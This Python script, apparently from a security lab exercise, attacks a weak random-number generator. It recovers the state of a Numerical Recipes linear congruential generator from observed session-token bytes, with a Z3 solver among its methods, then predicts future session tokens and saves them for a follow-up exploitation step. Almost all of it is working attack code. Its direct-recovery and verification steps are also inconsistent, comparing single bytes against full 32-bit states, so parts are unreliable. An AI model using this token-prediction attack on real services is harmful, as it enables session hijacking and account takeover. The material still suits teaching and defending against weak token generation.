"""
State Recovery Attack
Recovers the internal state of LCG from observed outputs

Mathematical Background:
LCG Formula: X(n+1) = (a * X(n) + c) mod m

If we know parameters (a, c, m) and observe outputs, we can:
1. Reconstruct the internal state
2. Predict all future outputs

Attack Vectors:
- Known parameters (common LCG implementations)
- Truncated outputs (partial state observation)
- Time-based seed guessing
"""

import json
from z3 import *
import sys


class LCGStateRecovery:
    """Recovers LCG internal state from observed outputs"""

    # Known LCG parameters (from Numerical Recipes)
    # These are the same as used in vulnerable backend
    A = 1664525
    C = 1013904223
    M = 2**32

    def __init__(self):
        self.recovered_state = None

    def recover_from_consecutive_outputs(self, outputs):
        """
        Recover state from consecutive LCG outputs

        Given X1, X2, X3 where:
        X2 = (a * X1 + c) mod m
        X3 = (a * X2 + c) mod m

        We can solve for the state.
        """
        if len(outputs) < 2:
            print("[!] Need at least 2 consecutive outputs")
            return None

        # Use first two outputs
        x1, x2 = outputs[0], outputs[1]

        print(f"\n[+] Attempting state recovery...")
        print(f"    X1 = {x1}")
        print(f"    X2 = {x2}")

        # For known parameters, we can directly verify:
        # X2 should equal (a * X1 + c) mod m
        expected_x2 = (self.A * x1 + self.C) % self.M

        if expected_x2 == x2:
            print(f"[+] SUCCESS! Outputs match LCG pattern")
            print(f"    Recovered state: {x1}")
            self.recovered_state = x1
            return x1
        else:
            print(f"[!] Outputs don't match expected LCG pattern")
            print(f"    Expected X2: {expected_x2}")
            print(f"    Actual X2: {x2}")
            return None

    def recover_with_z3(self, outputs):
        """
        Use Z3 SMT solver to recover state
        This works even with partial information
        """
        print("\n[+] Using Z3 solver for state recovery...")

        if len(outputs) < 3:
            print("[!] Need at least 3 outputs for Z3 solving")
            return None

        # Create Z3 variables
        s = Solver()
        state = BitVec('state', 32)  # 32-bit state

        # Add constraints for each observed transition
        # current_state = state
        # for i in range(len(outputs) - 1):
        #     next_state = (self.A * current_state + self.C) % self.M
        #     s.add(next_state == outputs[i + 1])
        #     current_state = next_state
        #
        # # Also constrain the first output
        # s.add(state == outputs[0])
        # Add constraints for each observed byte
        current_state = state

        # 约束1: 初始状态的低8位必须匹配第一个观测字节
        s.add((current_state & 0xFF) == outputs[0])

        for i in range(len(outputs) - 1):
            # 计算下一个状态 (Z3 BitVec 自动处理模 2^32 溢出，不需要 % M)
            next_state = self.A * current_state + self.C

            # 约束2: 下一个状态的低8位必须匹配下一个观测字节
            s.add((next_state & 0xFF) == outputs[i + 1])

            current_state = next_state
        # Solve
        print("[+] Solving constraints...")
        if s.check() == sat:
            model = s.model()
            recovered = model[state].as_long()
            print(f"[+] SUCCESS! Recovered state: {recovered}")
            self.recovered_state = recovered
            return recovered
        else:
            print("[!] No solution found")
            return None

    def predict_next(self, state, count=10):
        """Predict next N outputs from given state"""
        predictions = []
        current = state

        for _ in range(count):
            current = (self.A * current + self.C) % self.M
            predictions.append(current)

        return predictions

    def predict_tokens(self, state, count=5):
        """Predict full session tokens (32 hex chars)"""
        tokens = []
        current = state

        for _ in range(count):
            token_bytes = []

            # Generate 16 bytes (32 hex chars)
            for _ in range(16):
                current = (self.A * current + self.C) % self.M
                byte_val = current & 0xFF
                token_bytes.append(byte_val)

            token_hex = ''.join(f'{b:02x}' for b in token_bytes)
            tokens.append(token_hex)

        return tokens

    def verify_prediction(self, state, known_outputs):
        """
        Verify recovered state by predicting known outputs
        """
        print("\n[+] Verifying state recovery...")

        predictions = self.predict_next(state, len(known_outputs))

        matches = 0
        for i, (pred, actual) in enumerate(zip(predictions, known_outputs)):
            match = "✓" if pred == actual else "✗"
            print(f"    Output {i+1}: {match} (predicted: {pred}, actual: {actual})")
            if pred == actual:
                matches += 1

        accuracy = (matches / len(known_outputs)) * 100
        print(f"\n[+] Accuracy: {matches}/{len(known_outputs)} ({accuracy:.1f}%)")

        return accuracy == 100.0


def extract_outputs_from_tokens(tokens_data):
    """
    Extract LCG outputs from token hex strings
    Each token is generated by calling next() multiple times
    """
    outputs = []

    for token_data in tokens_data:
        token_hex = token_data['token_hex']

        # Parse first 8 hex characters (4 bytes = 1 LCG output)
        # Note: This depends on how tokens are generated
        # In our case, each byte is one truncated LCG output

        # Extract all 4-byte chunks
        # for i in range(0, min(len(token_hex), 32), 8):  # 8 hex chars = 4 bytes
        #     if i + 8 <= len(token_hex):
        #         chunk = token_hex[i:i+8]
        #         value = int(chunk, 16)
        #         outputs.append(value)
        # Extract BYTES (每个字节是一个独立的 LCG 输出)
        for i in range(0, len(token_hex), 2):  # 每次取 2 个 hex 字符 = 1 字节
            chunk = token_hex[i:i + 2]
            value = int(chunk, 16)
            outputs.append(value)
    return outputs[:20]  # Return first 20 for analysis


def main():
    """Main execution"""
    print("=" * 70)
    print(" LCG STATE RECOVERY ATTACK")
    print("=" * 70)

    # Load collected tokens
    try:
        with open('../results/collected_tokens.json', 'r') as f:
            data = json.load(f)
            tokens = data['tokens']
    except FileNotFoundError:
        print("\n[!] ERROR: collected_tokens.json not found")
        print("[!] Please run token_collector.py first")
        sys.exit(1)

    print(f"\n[+] Loaded {len(tokens)} tokens")

    # Extract LCG outputs from tokens
    outputs = extract_outputs_from_tokens(tokens)
    print(f"[+] Extracted {len(outputs)} LCG outputs")

    # Initialize attacker
    attacker = LCGStateRecovery()

    # Method 1: Direct recovery (for consecutive outputs)
    print("\n" + "=" * 70)
    print("METHOD 1: Direct State Recovery")
    print("=" * 70)

    state = attacker.recover_from_consecutive_outputs(outputs[:10])

    if state:
        # Verify with known outputs
        attacker.verify_prediction(state, outputs[10:20])

        # Predict future tokens
        print("\n" + "=" * 70)
        print("PREDICTING FUTURE TOKENS")
        print("=" * 70)

        print("\n[+] Generating predictions...")
        predicted_tokens = attacker.predict_tokens(state, count=5)

        print("\n[+] Predicted next 5 session tokens:")
        for i, token in enumerate(predicted_tokens, 1):
            print(f"    {i}. {token}")

        # Save predictions
        output = {
            'recovered_state': state,
            'lcg_parameters': {
                'a': attacker.A,
                'c': attacker.C,
                'm': attacker.M
            },
            'predicted_tokens': predicted_tokens
        }

        with open('../results/state_recovery_results.json', 'w') as f:
            json.dump(output, f, indent=2)

        print(f"\n[+] Results saved to state_recovery_results.json")
        print("\n[!] ATTACK SUCCESS!")
        print("[!] RNG state fully recovered - all future outputs predictable")

    # Method 2: Z3 solver (demonstration)
    print("\n" + "=" * 70)
    print("METHOD 2: Z3 SMT Solver (Alternative Method)")
    print("=" * 70)

    try:
        state_z3 = attacker.recover_with_z3(outputs[:5])
        if state_z3:
            print(f"[+] Z3 also recovered state: {state_z3}")
            # --- 新增：保存 Z3 的结果到文件 ---
            output = {
                'recovered_state': state_z3,
                'lcg_parameters': {
                    'a': attacker.A,
                    'c': attacker.C,
                    'm': attacker.M
                },
                'predicted_tokens': attacker.predict_tokens(state_z3, count=5)
            }

            with open('../results/state_recovery_results.json', 'w') as f:
                json.dump(output, f, indent=2)
            print(f"[+] Results saved to state_recovery_results.json (from Z3)")
            # --
    except Exception as e:
        print(f"[!] Z3 method failed: {e}")
        print("[!] (This is optional - Method 1 already succeeded)")

    print("\n" + "=" * 70)
    print("NEXT STEP: Run 'python predictor.py' to exploit the system")
    print("=" * 70)


if __name__ == "__main__":
    main()
